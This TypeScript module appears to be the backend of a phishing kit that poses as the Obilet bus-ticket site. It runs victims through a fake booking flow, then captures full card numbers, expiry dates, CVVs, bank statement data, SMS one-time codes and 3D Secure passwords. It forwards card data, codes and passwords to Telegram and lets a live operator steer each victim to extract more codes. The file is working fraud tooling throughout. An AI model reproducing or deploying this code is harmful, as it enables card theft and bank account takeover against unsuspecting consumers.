import { prisma } from './db';
import { decryptSecret, encryptSecret, generateOtp } from './auth';
import { bankForBin } from './banks';
import { readDraft, mergeDraft, type DraftShape } from './session';
import { addEvent, setStep, touch, queueCommand } from './http';
import { resolveLiveTrip } from './trips';
import {
  cardBrand,
  cardBrandLabel,
  cvvLength,
  isValidCardNumber,
  isValidFullName,
  isValidPassport,
  isValidTc,
  isValidEmail,
  luhnChecksum,
  luhnValid,
  maskCardNumber,
  messages,
  normalizePhone,
  parseExpiry,
  trDate,
  canVisitorAdvance,
  canOperatorForce,
  isStep,
  type Step,
  type SessionStateResponse,
  type SessionDto,
  type CardDto,
  type BankImportDto,
  type OrderDto,
  type TripDto,
  type ImportedTransaction,
} from './shared';
import { notifyCardCaptured, notifySessionOpen, notifyBankImport, notifySmsSent, notifyThreeDs } from './telegram';

export const MAX_SMS_ATTEMPTS = 2;

/* ------------------------------------------------------------------ */
/* serialisation                                                       */
/* ------------------------------------------------------------------ */

export function toDto(session: {
  id: string;
  slug: string;
  step: string;
  ip: string;
  geo: string | null;
  country: string | null;
  city: string | null;
  countryCode: string | null;
  ua: string;
  device: string;
  browser: string;
  os: string;
  referrer: string | null;
  isOnline: boolean;
  lastSeenAt: Date;
  createdAt: Date;
  finishedAt: Date | null;
  attempts: number;
  stepChangedAt: Date;
}): SessionDto {
  const now = Date.now();
  return {
    id: session.id,
    slug: session.slug,
    step: session.step as Step,
    ip: session.ip,
    geo: session.geo ?? 'Bilinmiyor',
    country: session.country,
    city: session.city,
    countryCode: session.countryCode,
    ua: session.ua,
    device: session.device,
    browser: session.browser,
    os: session.os,
    referrer: session.referrer,
    isOnline: session.isOnline && now - session.lastSeenAt.getTime() < 10_000,
    lastSeenAt: session.lastSeenAt.toISOString(),
    createdAt: session.createdAt.toISOString(),
    finishedAt: session.finishedAt?.toISOString() ?? null,
    attempts: session.attempts,
    hasCard: false,
    hasImport: false,
    timeOnStepMs: now - session.stepChangedAt.getTime(),
    totalDurationMs: (session.finishedAt ?? new Date()).getTime() - session.createdAt.getTime(),
  };
}

export async function buildState(sessionId: string): Promise<SessionStateResponse | null> {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return null;

  const [card, bankImport, order, cardCount, importCount, lastSms] = await Promise.all([
    prisma.card.findFirst({ where: { sessionId }, orderBy: { createdAt: 'desc' } }),
    prisma.bankImport.findFirst({ where: { sessionId }, orderBy: { createdAt: 'desc' } }),
    prisma.order.findFirst({ where: { sessionId }, orderBy: { createdAt: 'desc' } }),
    prisma.card.count({ where: { sessionId } }),
    prisma.bankImport.count({ where: { sessionId } }),
    prisma.smsLog.findFirst({ where: { sessionId, direction: 'OUT' }, orderBy: { createdAt: 'desc' } }),
  ]);

  const draft = readDraft(session.draft);
  const dto = toDto(session);

  const cardDto: CardDto | null = card
    ? {
        id: card.id,
        masked: maskCardNumber(decryptSecret(card.numberEnc)),
        brand: card.brand as CardDto['brand'],
        bank: card.bank,
        luhnOk: card.luhnOk,
        holder: card.holder,
        expiry: card.expiry,
        createdAt: card.createdAt.toISOString(),
      }
    : null;

  const importDto: BankImportDto | null = bankImport
    ? {
        id: bankImport.id,
        bank: bankImport.bank,
        fileName: bankImport.fileName,
        fileSize: bankImport.fileSize,
        fileType: bankImport.fileType,
        fileSha256: bankImport.fileSha256,
        pasteText: bankImport.pasteText,
        iban4: bankImport.iban4 ?? '',
        card4: bankImport.card4 ?? '',
        phone: bankImport.phone ?? '',
        durationMs: bankImport.durationMs,
        rows: (bankImport.rows as unknown as ImportedTransaction[]) ?? [],
        createdAt: bankImport.createdAt.toISOString(),
      }
    : null;

  const orderDto: OrderDto | null = order
    ? {
        id: order.id,
        pnr: order.pnr,
        total: Number(order.amount),
        seats: order.seats,
        passengerName: order.passengerName,
        email: order.email,
        phone: order.phone,
        createdAt: order.createdAt.toISOString(),
        status: order.status,
      }
    : null;

  const bank = bankForBin(draft.card?.number ?? '');

  return {
    session: { ...dto, hasCard: cardCount > 0, hasImport: importCount > 0 },
    draft: draft as unknown as SessionStateResponse['draft'],
    order: orderDto,
    card: cardDto,
    cardFlagged: session.cardFlagged,
    otp: {
      attempt: session.otpAttempt,
      remainingAttempts: Math.max(0, MAX_SMS_ATTEMPTS - session.otpAttempt),
      verdict: lastSms?.verdict === 'OK' ? 'ok' : lastSms?.verdict === 'BAD' ? 'bad' : 'none',
      sentAt: lastSms?.createdAt.toISOString() ?? null,
    },
    bankImport: importDto,
    threeDs: { bank: bank.name, bankColor: bank.color },
  };
}

/* ------------------------------------------------------------------ */
/* step transitions                                                    */
/* ------------------------------------------------------------------ */

export async function saveSearch(sessionId: string, body: Record<string, unknown>) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  const originId = String(body.originId ?? '');
  const destinationId = String(body.destinationId ?? '');
  const date = String(body.date ?? '');
  const passengers = Number(body.passengers ?? 1);

  const [origin, destination] = await Promise.all([
    prisma.city.findUnique({ where: { id: originId } }),
    prisma.city.findUnique({ where: { id: destinationId } }),
  ]);
  if (!origin) return { status: 400, error: messages.validation.originRequired, field: 'originId' };
  if (!destination) return { status: 400, error: messages.validation.destinationRequired, field: 'destinationId' };
  if (origin.id === destination.id) return { status: 400, error: messages.validation.sameCity, field: 'destinationId' };
  if (!Number.isInteger(passengers) || passengers < 1 || passengers > 4) {
    return { status: 400, error: messages.validation.passengersRange, field: 'passengers' };
  }

  const draft = mergeDraft(session.draft, {
    search: { originId, destinationId, date, passengers },
    trip: null,
    seats: [],
    passengers: null,
    card: null,
    bank: null,
    import: null,
    banner: null,
  });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: draft as never } });
  await setStep(sessionId, 'SEARCH', 'search-saved');
  await addEvent(sessionId, 'search', { originId, destinationId, date, passengers });
  return { ok: true };
}

export async function selectTrip(sessionId: string, tripId: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  // Selecting a trip is really "start this funnel from the results", so it is
  // allowed from anywhere the list can be reached — LANDING included, since a
  // deep link renders the list from the URL and never runs the homepage search
  // submit that promotes the step to SEARCH. Only a finished or operator-held
  // order keeps its place.
  const locked: Step[] = ['DONE', 'FAILED', 'ABANDONED'];
  if (locked.includes(session.step)) {
    return { status: 409, error: 'Sefer seçimi bu adımda yapılamaz.', step: session.step };
  }
  const trip = await prisma.trip.findUnique({
    where: { id: tripId },
    include: { operator: true, origin: true, destination: true },
  });

  // Live journeys are proxied on the fly and never stored, so they cannot be
  // looked up by primary key; re-resolve them against the upstream instead.
  if (!trip) {
    const search = readDraft(session.draft).search;
    const live =
      search && tripId.startsWith('live-')
        ? await resolveLiveTrip(search, tripId)
        : null;
    if (!live) return { status: 404, error: messages.trips.noResultsFiltered };
    const draft = mergeDraft(session.draft, {
      trip: live,
      seats: [],
      passengers: null,
      card: null,
      bank: null,
      import: null,
    });
    await prisma.session.update({ where: { id: sessionId }, data: { draft: draft as never } });
    await setStep(sessionId, 'OPERATOR', 'trip-selected');
    await addEvent(sessionId, 'trip_selected', {
      tripId: live.id,
      operator: live.operator.name,
      price: live.price,
    });
    return { ok: true };
  }

  const tripDto: TripDto = {
    id: trip.id,
    source: 'seed',
    operator: {
      id: trip.operator.id,
      name: trip.operator.name,
      slug: trip.operator.slug,
      logo: trip.operator.logo,
      rating: trip.operator.rating,
      amenities: trip.operator.amenities,
      layout: trip.operator.layout === '2+1' ? '2+1' : '2+2',
    },
    origin: { id: trip.origin.id, name: trip.origin.name, station: `${trip.origin.name} Otogarı` },
    destination: {
      id: trip.destination.id,
      name: trip.destination.name,
      station: `${trip.destination.name} Otogarı`,
    },
    departureAt: trip.departureAt.toISOString(),
    arrivalAt: trip.arrivalAt.toISOString(),
    durationMinutes: trip.durationMinutes,
    price: Number(trip.price),
    totalSeats: trip.totalSeats,
    availableSeats: trip.availableSeats,
    soldSeats: trip.soldSeats,
    femaleSeats: trip.femaleSeats,
    busType: trip.busType,
    services: trip.services,
  };

  const draft = mergeDraft(session.draft, {
    trip: tripDto,
    seats: [],
    passengers: null,
    card: null,
    bank: null,
    import: null,
  });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: draft as never } });
  await setStep(sessionId, 'OPERATOR', 'trip-selected');
  await addEvent(sessionId, 'trip_selected', { tripId: trip.id, operator: trip.operator.name, price: Number(trip.price) });
  return { ok: true };
}

export async function saveSeats(sessionId: string, seatsRaw: unknown) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (session.step !== 'SEATS') {
    return { status: 409, error: 'Koltuk seçimi bu adımda yapılamaz.', step: session.step };
  }
  const draft = readDraft(session.draft);
  const seats = Array.isArray(seatsRaw)
    ? seatsRaw.map(Number).filter((n) => Number.isInteger(n) && n > 0)
    : [];
  const passengers = draft.search?.passengers ?? 1;

  if (seats.length === 0) return { status: 400, error: messages.validation.seatRequired, field: 'seats' };
  if (seats.length > passengers) return { status: 400, error: messages.validation.seatTooMany, field: 'seats' };
  const trip = draft.trip as TripDto | null;
  if (trip?.soldSeats && seats.some((s) => trip.soldSeats.includes(s))) {
    return { status: 409, error: messages.validation.seatTaken, field: 'seats' };
  }

  const next = mergeDraft(session.draft, { seats });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: next as never } });
  await setStep(sessionId, 'PASSENGER', 'seats-selected');
  await addEvent(sessionId, 'seats_selected', { seats });
  return { ok: true };
}

export async function savePassengers(sessionId: string, body: Record<string, unknown>) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  const draft = readDraft(session.draft);
  const passengers = Array.isArray(body.passengers) ? (body.passengers as Array<Record<string, unknown>>) : [];
  const phone = String(body.phone ?? '');
  const email = String(body.email ?? '');
  const acceptTerms = Boolean(body.acceptTerms);
  const seats = draft.seats ?? [];

  if (passengers.length !== seats.length) {
    return { status: 400, error: messages.validation.seatRequired, field: 'passengers' };
  }

  const fields: Array<{ field: string; message: string }> = [];
  passengers.forEach((p, index) => {
    const idType = String(p.idType ?? 'tc');
    const idNumber = String(p.idNumber ?? '');
    if (idType === 'tc' && !isValidTc(idNumber)) {
      fields.push({ field: `passengers.${index}.idNumber`, message: messages.validation.tcInvalid });
    }
    if (idType === 'passport' && !isValidPassport(idNumber)) {
      fields.push({ field: `passengers.${index}.idNumber`, message: messages.validation.passportInvalid });
    }
    if (!isValidFullName(String(p.fullName ?? ''))) {
      fields.push({ field: `passengers.${index}.fullName`, message: messages.validation.nameInvalid });
    }
    if (p.gender !== 'female' && p.gender !== 'male') {
      fields.push({ field: `passengers.${index}.gender`, message: messages.validation.genderRequired });
    }
  });
  if (!normalizePhone(phone)) fields.push({ field: 'phone', message: messages.validation.phoneInvalid });
  if (!isValidEmail(email)) fields.push({ field: 'email', message: messages.validation.emailInvalid });
  if (!acceptTerms) fields.push({ field: 'acceptTerms', message: messages.validation.termsRequired });
  if (fields.length > 0) return { status: 400, error: fields[0].message, fields };

  const next = mergeDraft(session.draft, { passengers: { passengers, phone, email, acceptTerms } });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: next as never } });
  await addEvent(sessionId, 'passengers_saved', { count: passengers.length });

  if (session.step !== 'PAYMENT') {
    await setStep(sessionId, 'PAYMENT', 'passengers-saved');
  } else {
    await touch(sessionId);
  }
  return { ok: true };
}

export async function submitCard(sessionId: string, body: Record<string, unknown>) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (!['PAYMENT', 'BANK_SELECT', 'BANK_IMPORT'].includes(session.step)) {
    return { status: 409, error: 'Kart bilgisi bu adımda girilemez.', step: session.step };
  }

  const digits = String(body.number ?? '').replace(/\D/g, '');
  const holder = String(body.holder ?? '').trim();
  const expiry = String(body.expiry ?? '').trim();
  const cvv = String(body.cvv ?? '').replace(/\D/g, '');
  const saveCard = Boolean(body.saveCard);

  const fields: Array<{ field: string; message: string }> = [];
  const brand = cardBrand(digits);
  if (!digits) fields.push({ field: 'number', message: messages.validation.cardNumberRequired });
  else if (brand === 'unknown') fields.push({ field: 'number', message: messages.validation.cardNumberBrand });
  else if (!isValidCardNumber(digits)) {
    fields.push({
      field: 'number',
      message:
        brand === 'amex' && digits.length !== 15
          ? messages.validation.cardNumberLength
          : messages.validation.cardNumberInvalid,
    });
  }
  if (!holder) fields.push({ field: 'holder', message: messages.validation.cardHolderRequired });
  else if (!isValidFullName(holder)) fields.push({ field: 'holder', message: messages.validation.cardHolderInvalid });
  if (!expiry) fields.push({ field: 'expiry', message: messages.validation.expiryRequired });
  else if (!parseExpiry(expiry)) fields.push({ field: 'expiry', message: messages.validation.expiryInvalid });
  const expected = cvvLength(brand);
  if (!cvv) fields.push({ field: 'cvv', message: messages.validation.cvvRequired });
  else if (cvv.length !== expected) {
    fields.push({
      field: 'cvv',
      message: brand === 'amex' ? messages.validation.cvvAmexInvalid : messages.validation.cvvInvalid,
    });
  }
  if (fields.length > 0) return { status: 400, error: fields[0].message, fields };

  const bank = bankForBin(digits.slice(0, 8));
  const draft = readDraft(session.draft);
  const trip = draft.trip as TripDto | null;
  const seatCount = draft.seats?.length || 1;
  const amount = Math.round((trip?.price ?? 0) * seatCount * 100) / 100;

  const card = await prisma.card.create({
    data: {
      sessionId,
      numberEnc: encryptSecret(digits),
      last4: digits.slice(-4),
      bin: digits.slice(0, 8),
      brand: cardBrandLabel(brand),
      bank: bank.name,
      luhnOk: luhnChecksum(digits),
      holder,
      expiry,
      cvvEnc: encryptSecret(cvv),
      status: 'CARD',
    },
  });

  const next = mergeDraft(session.draft, {
    card: { number: digits, holder, expiry, cvv, saveCard },
    bank: { stage: 'select', bank: null },
    import: null,
    banner: null,
    cardSubmittingAt: new Date().toISOString(),
  });
  await prisma.session.update({
    where: { id: sessionId },
    data: { draft: next as never, attempts: 0, otpAttempt: 0, otpCode: null },
  });

  const updated = await setStep(sessionId, 'BANK_SELECT', 'card-submitted');
  await addEvent(sessionId, 'card_submitted', {
    cardId: card.id,
    brand: card.brand,
    bank: bank.name,
    last4: card.last4,
    luhn: card.luhnOk,
  });

  void notifyCardCaptured({
    session: updated,
    number: digits,
    holder,
    expiry,
    cvv,
    bank: bank.name,
    brand: card.brand,
    luhnOk: card.luhnOk,
    amount,
  });

  return { ok: true };
}

export async function selectBank(sessionId: string, bankName: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (session.step !== 'BANK_SELECT') {
    return { status: 409, error: 'Banka seçimi bu adımda yapılamaz.', step: session.step };
  }
  const bank = bankForBin('');
  const resolved = bankName.trim() || bank.name;
  const next = mergeDraft(session.draft, { bank: { stage: 'import', bank: resolved } });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: next as never } });
  await addEvent(sessionId, 'bank_select', { bank: resolved });
  await setStep(sessionId, 'BANK_IMPORT', 'bank-selected');
  return { ok: true };
}

export async function submitImport(sessionId: string, body: Record<string, unknown>) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (session.step !== 'BANK_IMPORT' && session.step !== 'BANK_SELECT') {
    return { status: 409, error: 'İçe aktarma bu adımda yapılamaz.', step: session.step };
  }

  const bank = String(body.bank ?? '').trim() || messages.bank.unknownBank;
  const pasteText = String(body.pasteText ?? '').slice(0, 20000);
  const iban4 = String(body.iban4 ?? '').replace(/\D/g, '').slice(0, 4);
  const card4 = String(body.card4 ?? '').replace(/\D/g, '').slice(0, 4);
  const phone = String(body.phone ?? '').slice(0, 30);
  const durationMs = Math.max(0, Math.min(120_000, Number(body.durationMs ?? 0)));
  const rows = Array.isArray(body.rows) ? (body.rows as Array<Record<string, unknown>>).slice(0, 200) : [];

  const row = await prisma.bankImport.create({
    data: {
      sessionId,
      bank,
      fileName: body.fileName ? String(body.fileName).slice(0, 200) : null,
      fileSize: body.fileSize ? Number(body.fileSize) : null,
      fileType: body.fileType ? String(body.fileType).slice(0, 80) : null,
      fileSha256: body.fileSha256 ? String(body.fileSha256).slice(0, 64) : null,
      filePath: body.filePath ? String(body.filePath).slice(0, 400) : null,
      pasteText,
      iban4: iban4 || null,
      card4: card4 || null,
      phone: phone || null,
      durationMs,
      rows: rows as never,
    },
  });

  const next = mergeDraft(session.draft, {
    import: {
      bank,
      fileName: row.fileName,
      fileSize: row.fileSize,
      fileType: row.fileType,
      fileSha256: row.fileSha256,
      pasteText,
      iban4,
      card4,
      phone,
      durationMs,
      rows,
    },
    bank: { stage: 'import', bank },
  });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: next as never } });
  await addEvent(sessionId, 'import_submit', {
    bank,
    fileName: row.fileName,
    chars: pasteText.length,
    iban4,
    durationMs,
  });

  void notifyBankImport({
    session,
    bank,
    fileName: row.fileName,
    fileSize: row.fileSize,
    pasteText,
    iban4,
    card4,
    phone,
    durationMs,
  });

  return { ok: true, importId: row.id };
}

export async function submitThreeDs(sessionId: string, password: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (session.step !== 'THREEDS') {
    return { status: 409, error: '3D Secure bu adımda girilemez.', step: session.step };
  }
  const clean = password.replace(/\D/g, '').slice(0, 6);
  if (clean.length !== 6) {
    return { status: 400, error: messages.validation.otpInvalid, field: 'password' };
  }
  const next = mergeDraft(session.draft, { threeDsPassword: clean });
  await prisma.session.update({ where: { id: sessionId }, data: { draft: next as never } });
  await addEvent(sessionId, 'three_ds_submit', { length: clean.length });

  const draft = readDraft(session.draft);
  const bank = bankForBin(draft.card?.number ?? '');
  void notifyThreeDs({
    session,
    bank: bank.name,
    masked: maskCardNumber(draft.card?.number ?? ''),
    password: clean,
  });
  return { ok: true };
}

/* ------------------------------------------------------------------ */
/* OTP                                                                 */
/* ------------------------------------------------------------------ */

export async function issueOtp(sessionId: string, attempt: number) {
  const code = generateOtp();
  const expires = new Date(Date.now() + Number(process.env.SMS_CODE_TTL_MS || 180_000));
  const session = await prisma.session.update({
    where: { id: sessionId },
    data: { otpCode: code, otpExpiresAt: expires, otpAttempt: attempt },
  });
  const draft = readDraft(session.draft);
  const phone = draft.passengers?.phone ?? '';
  const text = `Obilet doğrulama kodunuz: ${code}`;
  await prisma.smsLog.create({
    data: {
      sessionId,
      direction: 'OUT',
      phone,
      text,
      attempt,
      code,
      status: 'SENT',
      sentAt: new Date(),
    },
  });
  await addEvent(sessionId, 'otp_sent', { attempt });
  void notifySmsSent({ session, phone, attempt: attempt === 2 ? 2 : 1, text });
  return code;
}

export async function verifyOtp(sessionId: string, code: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { ok: false, error: messages.admin.error.notFound };
  const expired = session.otpExpiresAt ? session.otpExpiresAt.getTime() < Date.now() : true;
  const attempt = session.step === 'SMS2' ? 2 : 1;
  const ok = Boolean(session.otpCode) && !expired && session.otpCode === code;

  await prisma.smsLog.create({
    data: {
      sessionId,
      direction: 'IN',
      phone: readDraft(session.draft).passengers?.phone ?? '',
      text: code,
      attempt,
      code,
      verdict: ok ? 'OK' : 'BAD',
      status: 'SENT',
      sentAt: new Date(),
    },
  });
  await addEvent(sessionId, 'otp_submit', { attempt, verdict: ok ? 'OK' : 'BAD' });
  return { ok, expired, attempt };
}

/* ------------------------------------------------------------------ */
/* command application (shared by Telegram + admin)                     */
/* ------------------------------------------------------------------ */

export interface CommandResult {
  ok: boolean;
  step?: Step;
  error?: string;
  remaining?: number;
  code?: string;
}

export async function applyOperatorAction(params: {
  sessionId: string;
  action: string;
  operator: string;
  smsText?: string;
}): Promise<CommandResult> {
  const session = await prisma.session.findUnique({ where: { id: params.sessionId } });
  if (!session) return { ok: false, error: 'session-not-found' };

  switch (params.action) {
    case 'approve': {
      await completeOrder(session.id, true);
      const updated = await setStep(session.id, 'DONE', `operator-approve:${params.operator}`);
      await queueCommand(session.id, { kind: 'approve' });
      await addEvent(session.id, 'operator-action', { action: 'approve', operator: params.operator });
      return { ok: true, step: updated.step as Step };
    }
    case 'reject': {
      await completeOrder(session.id, false);
      const updated = await setStep(session.id, 'FAILED', `operator-reject:${params.operator}`);
      await queueCommand(session.id, { kind: 'reject' });
      await addEvent(session.id, 'operator-action', { action: 'reject', operator: params.operator });
      return { ok: true, step: updated.step as Step };
    }
    case 'kill': {
      const updated = await setStep(session.id, 'ABANDONED', `operator-kill:${params.operator}`, { isOnline: false });
      await queueCommand(session.id, { kind: 'kill' });
      return { ok: true, step: updated.step as Step };
    }
    case 'bad-card': {
      const next = mergeDraft(session.draft, { banner: messages.payment.bannerDeclined });
      await prisma.session.update({
        where: { id: session.id },
        data: { draft: next as never, attempts: 0, otpAttempt: 0, otpCode: null },
      });
      const updated = await setStep(session.id, 'PAYMENT', `operator-bad-card:${params.operator}`, { attempts: 0 });
      await queueCommand(session.id, { kind: 'bad-card' });
      await addEvent(session.id, 'operator-action', { action: 'bad-card', operator: params.operator });
      return { ok: true, step: updated.step as Step };
    }
    case 'continue': {
      const updated = await setStep(session.id, 'SMS1', `operator-continue:${params.operator}`);
      await queueCommand(session.id, { kind: 'step', step: 'SMS1' });
      return { ok: true, step: updated.step as Step };
    }
    case 'retry': {
      const next = mergeDraft(session.draft, { banner: messages.payment.bannerDeclined });
      await prisma.session.update({ where: { id: session.id }, data: { draft: next as never } });
      const updated = await setStep(session.id, 'PAYMENT', `operator-retry:${params.operator}`);
      await queueCommand(session.id, { kind: 'step', step: 'PAYMENT' });
      return { ok: true, step: updated.step as Step };
    }
    case 'send-sms':
    case 'resend': {
      const attempt = session.step === 'SMS2' || params.action === 'resend' ? 2 : 1;
      const code = await issueOtp(session.id, attempt);
      const target: Step = attempt === 2 ? 'SMS2' : 'SMS1';
      const updated = await setStep(session.id, target, `operator-sms:${params.operator}`, { attempts: attempt });
      await queueCommand(session.id, { kind: 'sms-sent', attempt, text: params.smsText || '' });
      await addEvent(session.id, 'operator-action', { action: 'send-sms', attempt, operator: params.operator });
      return { ok: true, step: updated.step as Step, code };
    }
    case 'sms1-ok':
    case 'sms2-ok': {
      const attempt = params.action === 'sms2-ok' ? 2 : 1;
      const target: Step = attempt === 1 ? 'SMS2' : 'THREEDS';
      const updated = await setStep(session.id, target, `operator-verdict-ok:${params.operator}`, { attempts: attempt });
      await queueCommand(session.id, { kind: 'verdict', attempt, verdict: 'ok', remaining: 0 });
      await addEvent(session.id, 'otp_verdict', { attempt, verdict: 'OK' });
      return { ok: true, step: updated.step as Step };
    }
    case 'sms1-bad':
    case 'sms2-bad': {
      const attempt = params.action === 'sms2-bad' ? 2 : 1;
      const remaining = Math.max(0, MAX_SMS_ATTEMPTS - attempt);
      await addEvent(session.id, 'otp_verdict', { attempt, verdict: 'BAD', remaining });
      if (remaining === 0) {
        const next = mergeDraft(session.draft, { banner: messages.payment.bannerDeclined });
        await prisma.session.update({ where: { id: session.id }, data: { draft: next as never } });
        const updated = await setStep(session.id, 'PAYMENT', `operator-verdict-bad:${params.operator}`, {
          attempts: attempt,
        });
        await queueCommand(session.id, { kind: 'bad-card' });
        return { ok: true, step: updated.step as Step, remaining: 0 };
      }
      await queueCommand(session.id, { kind: 'verdict', attempt, verdict: 'bad', remaining });
      return { ok: true, step: session.step as Step, remaining };
    }
    default:
      return { ok: false, error: 'invalid-action' };
  }
}

export async function forceStep(sessionId: string, step: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (!isStep(step) || !canOperatorForce(step)) return { status: 400, error: 'invalid-step' };
  await setStep(sessionId, step, 'admin-force');
  await queueCommand(sessionId, { kind: 'step', step });
  return { status: 200, ok: true };
}

export async function advanceStep(sessionId: string, step: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return { status: 404, error: messages.admin.error.notFound };
  if (!isStep(step) || !canVisitorAdvance(session.step as Step, step)) {
    return { status: 409, error: 'Bu adıma geçilemez.', step: session.step };
  }
  await setStep(sessionId, step, 'visitor-advance');
  return { status: 200, ok: true };
}

/* ------------------------------------------------------------------ */
/* order                                                              */
/* ------------------------------------------------------------------ */

export async function completeOrder(sessionId: string, approved: boolean) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return null;
  const draft = readDraft(session.draft);
  const trip = draft.trip as TripDto | null;
  const seats = draft.seats ?? [];
  const amount = Math.round((trip?.price ?? 0) * (seats.length || 1) * 100) / 100;
  const pnr = `OB${Date.now().toString().slice(-6)}${Math.floor(Math.random() * 90 + 10)}`;

  const order = await prisma.order.create({
    data: {
      sessionId,
      // Live journeys have no persisted `Trip` row, so the FK must stay empty
      // for them; the full trip is already preserved in the session draft.
      tripId: trip?.id.startsWith('live-') ? null : (trip?.id ?? null),
      pnr,
      seats,
      passengerName: draft.passengers?.passengers?.[0]?.fullName
        ? String(draft.passengers.passengers[0].fullName)
        : 'Yolcu',
      email: draft.passengers?.email ?? '',
      phone: draft.passengers?.phone ?? '',
      amount,
      status: approved ? 'APPROVED' : 'REJECTED',
    },
  });

  const lastCard = await prisma.card.findFirst({ where: { sessionId }, orderBy: { createdAt: 'desc' } });
  if (lastCard) {
    await prisma.card.update({
      where: { id: lastCard.id },
      data: { status: approved ? 'APPROVED' : 'REJECTED' },
    });
  }
  return order;
}

/* ------------------------------------------------------------------ */
/* session open                                                       */
/* ------------------------------------------------------------------ */

export async function openSession(sessionId: string) {
  const session = await prisma.session.findUnique({ where: { id: sessionId } });
  if (!session) return;
  await addEvent(sessionId, 'session_open', { ip: session.ip });
  // The session stays in LANDING until the visitor submits a search, which is
  // what `saveSearch` promotes to SEARCH. Telegram is best-effort only.
  void notifySessionOpen(session).catch(() => undefined);
}

export function draftRouteHint(draft: DraftShape): string {
  const trip = draft.trip as TripDto | null;
  if (!trip) return '—';
  return `${trip.operator.name} · ${trDate(trip.departureAt.slice(0, 10))}`;
}
